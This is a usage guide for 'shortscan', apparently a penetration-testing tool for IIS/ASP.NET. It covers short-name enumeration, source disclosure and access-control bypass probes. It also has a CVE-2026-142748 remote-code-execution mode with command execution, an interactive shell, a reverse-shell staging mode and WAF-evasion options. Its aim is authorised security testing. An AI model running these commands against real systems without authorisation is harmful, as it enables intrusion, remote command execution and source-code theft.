# Shortscan usage guide

Worked examples and limits for each technique. For installation and a quick start,
see the [README](../README.md). For every option, run `shortscan --help`.

- [Basic options](#basic-options)
- [NemesIIS (CVE-2026-142748)](#nemesiis-cve-2026-142748)
- [Protected folders and source disclosure](#protected-folders-and-source-disclosure)
- [Testing an exact alias](#testing-an-exact-alias)
- [Access-control bypass](#access-control-bypass)
- [Sibling recovery](#sibling-recovery)
- [WebDAV name recovery](#webdav-name-recovery)
- [Crawled references](#crawled-references)
- [Wordlists and candidate probing](#wordlists-and-candidate-probing)
- [The allow-copy oracle](#the-allow-copy-oracle)
- [Selecting groups and exporting candidates](#selecting-groups-and-exporting-candidates)
- [Code layout](#code-layout)

## Basic options

This example sets multiple custom headers by using `--header`/`-H` multiple times:
```
shortscan -H 'Host: gibson' -H 'Authorization: Basic ZGFkZTpsMzN0' https://www.example.org/
```

To check whether a site is vulnerable without performing file enumeration use:
```
shortscan --is-vuln https://www.example.org/
```

To scan many hosts at once, pipe a list on stdin and fan out with `--parallel`:
```
cat hosts.txt | shortscan --parallel 10 --maxtime 300
```

## NemesIIS (CVE-2026-142748)

**CVE-2026-142748 (NemesIIS)** is an unauthenticated RCE in IIS + ASP.NET
Framework (below 4.6.2, unpatched before the 2026-12-08 fix). The exploit path
is a cookieless `/(X(A))/` token plus a `...` traversal into the WinSxS
`aspnet_webadmin` page, sent over a raw socket.

Without `--cmd`, `--nemesiis` only **validates** the flaw: it makes the target
compile and run a benign payload that echoes a random marker and the machine
name. This check also runs on its own, once per IIS host, under `--auto`/`--full`
(quiet unless the host is vulnerable).

```sh
# Benign check only
shortscan --nemesiis https://www.example.org/

# Run a command (as the w3wp.exe app-pool identity)
shortscan --nemesiis --cmd "whoami /all" https://www.example.org/
```

> [!WARNING]
> `--cmd` runs the command on the target. Use it only with written
> authorisation.

### Injection techniques

`--nemesiis-technique` selects how the payload is injected. The default, `auto`,
sweeps `universal` then `csharp` and stops at the first hit (check only).

| Technique | Needs | Notes |
| --- | --- | --- |
| `universal` | Webroot on drive C: | Injects a WinSxS VB page; no existing page required |
| `csharp` | None | Injects into `DefaultWsdlHelpGenerator.aspx`; works on worker pools running CLR v1.1/v2.0 |
| `page`, `page-cookieless` | An existing VB `.aspx` (`--nemesiis-page`) | Cookieless form bypasses `maxUrlLength` |

### Execution modes

With `--cmd`, `--nemesiis-exec` controls how output comes back:

| Mode | Requests | Output | Disk artifact |
| --- | --- | --- | --- |
| `temp` (default) | 2 | stdout + stderr via `%TEMP%` | Yes |
| `shell` | 1 | stdout, in the response body | No |
| `psi` | 1 | stdout + stderr (needs a raised `--nemesiis-max-segment`) | No |
| `stage` | 1 | none (fire-and-forget, for reverse shells and stagers) | No |
| `inline` | 1 | stdout (csharp only; command embedded, smallest payload) | No |

### Other options

```sh
# Interactive shell: finds a landing page once, then reuses it (1-2 requests per command)
shortscan --nemesiis --nemesiis-shell https://www.example.org/

# WAF bypass: vary the URL shape (plain|case|backslash|combo|sweep)
shortscan --nemesiis --nemesiis-url-style sweep https://www.example.org/
```

`--nemesiis-winsxs` pins a WinSxS directory name, `--nemesiis-base-path` sets a
child application's virtual directory (for example `/owa/auth`), and
`--nemesiis-dots` raises the `...` traversal depth for a deep webroot.

## Protected folders and source disclosure

To test for Source Code Disclosure in ASP.NET `::$INDEX_ALLOCATION` and `:$i30:$INDEX_ALLOCATION` vulnerabilities:
```
shortscan http://www.example.org/bin -i -w ~/wordlists/rainbow/dll.rainbow --full-url --autocomplete method
```

If a proxy or path-signature rule blocks the literal cookieless form, retry the
confirmed disclosure path with the parser-aware asymmetric representation:

```
shortscan http://www.example.org/bin -i \
  --session-style empty \
  --session-encoding asymmetric \
  -w ~/wordlists/rainbow/dll.rainbow --full-url
```

The first modifier is emitted as `%28S()%29`; the second as
`%28S%28%29%29`. This is an evasion representation for an already vulnerable
pipeline, not a bypass for a fully patched ASP.NET Framework installation.
Use `--session-encoding asymmetric-full` to emit the second modifier as
`%28%53%28%29%29`. Both forms were validated against the same byte-identical
artifact; the fully encoded form increases representation diversity without
changing the underlying vulnerability or patch status.

## Testing an exact alias

To test a known exact 8.3 alias without DOS wildcards or response bodies:

```
shortscan https://www.example.org/Content/images/ \
  --exact-short 'IMAGEM~1.JPG' \
  --exact-short-profile auto \
  --exact-short-method auto \
  --exact-short-repeats 3 \
  --full-url
```

The first `auto` profile emits a path shaped like:

```
/%28S(d)%29/Content/images/IMAGEM/%28%53%28%64%29%29%7E1.JPG
```

The native filter consumes the first standalone modifier. After one decode,
the managed modifier is removed and its surrounding slash is joined, yielding
`/Content/images/IMAGEM~1.JPG` late in the pipeline. Each round also probes two
same-length aliases such as `IMAGEZ~1.JPG` and `IMAGEQ~1.JPG`. A stable
candidate/control difference is useful evidence of exact-alias handling, but
it does not recover the LFN or prove that a guessed long filename owns `~1`.
For a nested ASP.NET application, set its boundary explicitly, for example
`--exact-short-app-root /webform/`; the target directory must be below it.
Use `-o ndjson` or `-o csv` to feed the result to another tool.

## Access-control bypass

To test whether a cookieless managed-only token bypasses a native, `<location>`-scoped
control (authentication, ipSecurity, requestFiltering, require-SSL or app-pool
isolation), point `--bypass-probe` at the guarded managed endpoint:

```
shortscan --bypass-probe https://www.example.org/secure/Panel.aspx
```

Give it a directory instead and it scans first, then probes every managed-handler
endpoint the scan resolves:

```
shortscan --bypass-probe -w names.rainbow https://www.example.org/secure/
```

The probe is read-only. It only reports a candidate when a managed-only form
executes the real resource and resolves it distinctly from a non-existent sibling,
while the canonical form stays blocked and the invalid lowercase-tag control never
executes. The baseline status names the likely native control, and the confirmation
(FREB/substatus, or an `APP_POOL_ID` echo for an app-pool crossing) is left to the
analyst. `--apppool-probe` and `--location-probe` are aliases of this mode.

## Sibling recovery

To pivot from a verified long stem into related archives, certificate
containers, backups, or the same alias prefix below a recursively scanned
directory:

```
shortscan --sibling-recovery -w names.rainbow https://www.example.org/
```

For example, after confirming `COMERCIAL` from `COMERC~1`, an observed
`COMERC~1.RAR` adds `COMERCIAL.RAR` as a high-priority `sibling-stem`
candidate. The request still has to satisfy the normal method, status, or
distance oracle before it is reported.

## WebDAV name recovery

When the target advertises WebDAV, recover the full long names past the 6+3
truncation and flag the requestFiltering-hidden ones:

```
shortscan --webdav https://www.example.org/app/
```

Any confirmed 8.3 alias is tied to the full name `PROPFIND` recovers
(`AdministratorNotes.txt ← ADMINI~1.TXT`), and children a direct `GET` refuses
(`web.config`, `/bin`, `App_Data`, `*.bak`/`*.config`) are marked
`[HIDDEN-NAME/high]`. It recovers names, not blocked file content.

## Crawled references

To turn public application references into a small target-specific wordlist:

```
shortscan --crawl-references \
  --crawl-seed /sis_erp/sis.login.aspx \
  --crawl-max-pages 24 \
  --crawl-max-depth 2 \
  http://www.example.org/
```

For example, an HTML reference to `sis/login.js` followed by the JavaScript
literal `sis.seguranca.wprecuperasenha.aspx` adds the path components and full
filename as `reference` candidates. Only same-origin `GET` requests are made;
forms are not submitted, cross-origin assets are ignored, and each response is
limited to `--crawl-body-limit` bytes. The target base URL is always a seed, so
`--crawl-seed` is needed only for additional known pages/assets.
References are also checksummed in memory. This lets a literal such as
`PRIMAX5145` become a `reference-checksum` candidate for `PR45F4~1`, even
though the classic six-character prefix no longer appears in the hashed alias.
Modern and Windows Server 2003/XP checksum variants are considered, and the
candidate still has to pass the selected HTTP oracle before it is reported.
For enumerated `.BR` and `.GZ` aliases, public asset references also produce
precompressed companions: `service-worker.js` can seed
`service-worker.js.br` as a `reference-compressed` candidate. This is useful
for PWA/Workbox/Blazor deployments where compressed artifacts are present on
disk but are not linked directly.
Use `--reference-only` in the same command to avoid loading any configured
rainbow table.

## Wordlists and candidate probing

Large custom rainbow tables are deferred automatically. This command returns without parsing the table when the target is not vulnerable:

```
shortscan -w huge-custom.rainbow https://www.example.org/
```

To augment normal autocomplete with common full extensions (`LOGIN~1.ASP` can yield `Login.aspx`):

```
shortscan --known-extensions -w names.txt https://www.example.org/
```

To probe every long-name candidate and accept only a `200` response that differs from the same-extension baseline:

```
shortscan --probe-candidates --probe-status 200 -w names.txt https://www.example.org/
```

Use a previously calibrated same-status exact-LFN profile (example only; the
working method and suffix are target-specific):

```
shortscan --probe-candidates \
  --probe-status 404 \
  --probe-oracle distance \
  --probe-method OPTIONS \
  --probe-suffix '/~1.rem' \
  --probe-body-limit 4096 \
  -w names.txt https://www.example.org/
```

The distance mode samples random files with the same extension, method, and
suffix before promoting a same-status body difference. It never reads more than
`--probe-body-limit` bytes per response. `--probe-method` is deliberately
restricted to `GET`, `HEAD`, `OPTIONS`, `TRACE`, `DEBUG`, `PROPFIND`, and `_`;
the recovery workflow will not issue a mutating WebDAV/HTTP method.

## The allow-copy oracle

When a WebDAV/StaticFile conflict makes existing and missing candidates both
return 405, use the capability-header oracle:

```text
shortscan --probe-candidates \
  --probe-short 'PAGEDL~1.DLL' \
  --probe-oracle allow-copy \
  -w names.rainbow https://www.example.org/
```

`allow-copy` always sends read-only `PROPFIND Depth:0`; it never sends `COPY`.
For a previously calibrated directory-attribute cell, the same controlled
oracle can be carried in a suffix:

```text
shortscan --probe-candidates \
  --probe-short 'LARGED~1' \
  --probe-oracle allow-copy \
  --probe-suffix '::$BITMAP' \
  -w names.txt https://www.example.org/
```

The same mechanism can verify a known or wordlist-derived NTFS named stream
without retrieving its bytes:

```text
shortscan --probe-candidates \
  --probe-short 'SERVIC~1.BR' \
  --probe-oracle allow-copy \
  --probe-suffix ':Zone.Identifier:$DATA' \
  -w names.txt https://www.example.org/
```

## Selecting groups and exporting candidates

Select recovery groups through one or more enumerated short names by repeating `--probe-short`:

```
shortscan --probe-candidates \
  --probe-short 'LOGIN~1.ASP' \
  --probe-short 'APP~1.DLL' \
  -w names.rainbow https://www.example.org/
```

If `APP~1.DLL` and `APP~2.DLL` share the same six-character stem and extension,
the long-name candidates are tested once as `APP~*.DLL`; selecting either alias
does not assert a one-to-one ordinal mapping.

Generate candidate URLs without sending the candidate `GET` requests, then validate them with another tool:

```
shortscan -a none --candidate-output candidates.txt -w names.txt https://www.example.org/
httpx -l candidates.txt -mc 200
```

## Code layout

The scanner package is split by responsibility; the main files are listed below. Go compiles all files in the
same `package shortscan` together, so this is modular without adding runtime
indirection:

```
cli.go          command-line parsing, validation and dispatch
transport.go    HTTP client, retries, rate limiting and bounded reads
wordlist.go     deferred plain/rainbow loading
cookieless.go   session modifiers and disclosure-path rewriting
recovery.go     autocomplete, candidate-probe and response oracles
allowcopy.go    read-only WebDAV Allow/COPY differential
translate.go    paired Translate:f exact-LFN differential
sibling.go      verified sibling-stem knowledge
collision.go    checksum-mask and collision-ancestry long-name reconstruction
references.go   bounded HTML/JS/CSS reference recovery
aliasprobe.go   standalone --exact-short bodyless alias differential
bitmapprofile.go read-only $BITMAP directory-index/high-water profile
bypass.go       unified --bypass-probe cookieless native-control bypass
source.go       --retrieve direct 8.3 disclosure and --source-probe chain
nemesiis.go     --nemesiis CVE-2026-142748 unauth RCE check + --cmd exploit
indexchain.go   -i/--full reserved ASP.NET folder ::$INDEX_ALLOCATION sweep
fingerprint.go  conservative IIS/ASP.NET/WebDAV signal classification
customsfn.go    --custom-sfn custom short-name content read
peinspect.go    inline PE/.NET metadata summary for disclosed assemblies
webdav.go       --webdav PROPFIND Depth:1 full-name lift and hidden-name flag
progress.go     live stderr status bar + per-host --parallel output buffering
output.go       human and structured output
desync.go       --desync-probe request-smuggling preconditions (HTTP/2 in desync_h2.go)
dirconfirm.go   wildcard-free directory alias confirmation
dirwordlist.go  -d directory discovery
pathinfoprobe.go --pathinfo-probe PathInfo-as-path detection
stembrute.go    --brute stem completion
tildecont.go    --tilde-continuation literal ~N long names
shortscan.go    short-name enumeration and scan orchestration
```

Supporting library packages live alongside the scanner:

```
pkg/hashrecover  meet-in-the-middle inversion of the 16-bit collision checksum
pkg/shortutil    8.3 name/checksum generation and the shortutil CLI
pkg/dotnetmeta   dependency-free .NET assembly metadata reader (shortloot / peinspect)
pkg/levenshtein  edit-distance oracle for response-body comparison
```
